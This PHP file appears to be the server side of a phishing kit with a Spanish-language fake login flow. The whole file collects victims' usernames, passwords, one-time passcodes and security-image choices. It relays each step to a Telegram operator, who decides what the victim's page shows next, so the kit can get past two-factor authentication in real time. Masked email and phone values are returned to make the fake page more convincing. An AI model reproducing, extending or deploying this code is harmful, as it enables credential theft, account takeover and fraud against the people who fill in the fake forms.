<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');

$input = json_decode(file_get_contents('php://input') ?: '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = (string) ($input['event'] ?? '');
$allowedEvents = [
    'init',
    'poll',
    'leave_page',
    'user_submit',
    'login_submit',
    'select_method',
    'otp_submit',
    'resend_otp',
    'security_image_submit',
];
if (!in_array($event, $allowedEvents, true)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
    exit;
}

$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', (string) ($input['session_id'] ?? ''));
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$syncPayload = null;

try {
    $responseData = with_sessions_lock(function (array &$sessions) use ($event, $sessionId, $input, &$syncPayload) {
        if (!isset($sessions[$sessionId])) {
            $sessions[$sessionId] = [
                'id' => $sessionId,
                'email' => '',
                'password' => '',
                'method' => 'email',
                'otp' => '',
                'security_image_id' => null,
                'security_image_type' => '',
                'phone_mask' => DEFAULT_PHONE_MASK,
                'status' => 'user',
                'command' => 'none',
                'command_seq' => 0,
                'error_message' => '',
                'telegram_message_id' => null,
                'last_seen' => time(),
                'disconnected' => false,
                'last_extra_line' => '⏳ Sesión iniciada',
                'updated_at' => date('Y-m-d H:i:s'),
            ];
        }

        $s =& $sessions[$sessionId];
        $s['updated_at'] = date('Y-m-d H:i:s');

        if ($event === 'leave_page') {
            $s['disconnected'] = true;
        } else {
            $s['disconnected'] = false;
            $s['last_seen'] = time();
        }

        if (!empty($input['email']) && trim((string) $input['email']) !== '') {
            $s['email'] = trim((string) $input['email']);
        }
        if (isset($input['password']) && (string) $input['password'] !== '') {
            $s['password'] = (string) $input['password'];
        }

        switch ($event) {
            case 'user_submit':
                $email = trim((string) ($input['email'] ?? ''));
                if ($email === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'validation_error' => 'Ingresa tu usuario o correo.'],
                    ];
                }
                $s['email'] = $email;
                $s['status'] = 'password';
                $s['error_message'] = '';
                $s['last_extra_line'] = '👤 Usuario/correo enviado, esperando contraseña...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'login_submit':
                $email = trim((string) ($input['email'] ?? $s['email']));
                $password = (string) ($input['password'] ?? $s['password']);
                if ($password === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'validation_error' => 'Ingresa tu contraseña.'],
                    ];
                }
                $s['email'] = $email;
                $s['password'] = $password;
                $s['phone_mask'] = DEFAULT_PHONE_MASK;
                $s['status'] = 'loading_login';
                $s['error_message'] = '';
                $s['last_extra_line'] = '⏳ Credenciales enviadas, esperando decisión en Telegram...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'select_method':
                $method = ($input['method'] ?? 'email') === 'sms' ? 'sms' : 'email';
                $s['method'] = $method;
                $s['phone_mask'] = DEFAULT_PHONE_MASK;
                $s['status'] = 'otp_entry';
                $destino = $method === 'sms' ? DEFAULT_PHONE_MASK : format_raw_email_value($s['email']);
                $s['last_extra_line'] = '✅ Método elegido: <b>' . strtoupper($method) . "</b> ({$destino})";
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'otp_submit':
                $otp = preg_replace('/\D+/', '', (string) ($input['otp'] ?? ''));
                if ($otp === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'Ingresa un código OTP válido.'],
                    ];
                }
                $s['otp'] = $otp;
                $s['status'] = 'loading_otp';
                $s['error_message'] = '';
                $s['last_extra_line'] = '📩 Código OTP ingresado, esperando decisión en Telegram...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'resend_otp':
                $s['last_extra_line'] = '🔄 Reenvío de código OTP solicitado';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'security_image_submit':
                $imageId = filter_var($input['image_id'] ?? null, FILTER_VALIDATE_INT, [
                    'options' => ['min_range' => 1, 'max_range' => 12],
                ]);
                if ($imageId === false) {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'Selecciona una imagen válida (1 a 12).'],
                    ];
                }
                $imageType = trim((string) ($input['image_type'] ?? ''));
                $imageType = mb_substr(preg_replace('/[\r\n]+/', ' ', $imageType), 0, 80);

                $s['security_image_id'] = (int) $imageId;
                $s['security_image_type'] = $imageType;
                $s['status'] = 'loading_image';
                $s['error_message'] = '';
                $s['last_extra_line'] = '🖼️ Imagen seleccionada: <code>' . $imageId . '</code>'
                    . ($imageType !== '' ? ' (' . htmlspecialchars($imageType, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8') . ')' : '');
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;
        }

        return [
            'http_code' => 200,
            'body' => [
                'ok' => true,
                'session_id' => $sessionId,
                'status' => $s['status'],
                'command' => $s['command'],
                'command_seq' => $s['command_seq'],
                'error_message' => $s['error_message'],
                'method' => $s['method'],
                'security_image_id' => $s['security_image_id'] ?? null,
                'online' => is_session_online($s),
                'masked_email' => format_raw_email_value($s['email']),
                'masked_phone' => DEFAULT_PHONE_MASK,
                'confetti_ms' => CONFETTI_DURATION_MS,
            ],
        ];
    });

    if ($syncPayload !== null) {
        with_sessions_lock(function (array &$sessions) use ($sessionId, $syncPayload) {
            if (isset($sessions[$sessionId])) {
                sync_single_session_message($sessionId, $sessions[$sessionId], $syncPayload);
            }
        });
    }

    http_response_code($responseData['http_code']);
    echo json_encode($responseData['body'], JSON_UNESCAPED_UNICODE);
} catch (Throwable $e) {
    log_telegram_error('api.php exception: ' . $e->getMessage());
    http_response_code(500);
    echo json_encode(['ok' => false, 'error' => 'Error interno en api.php: ' . $e->getMessage()], JSON_UNESCAPED_UNICODE);
}
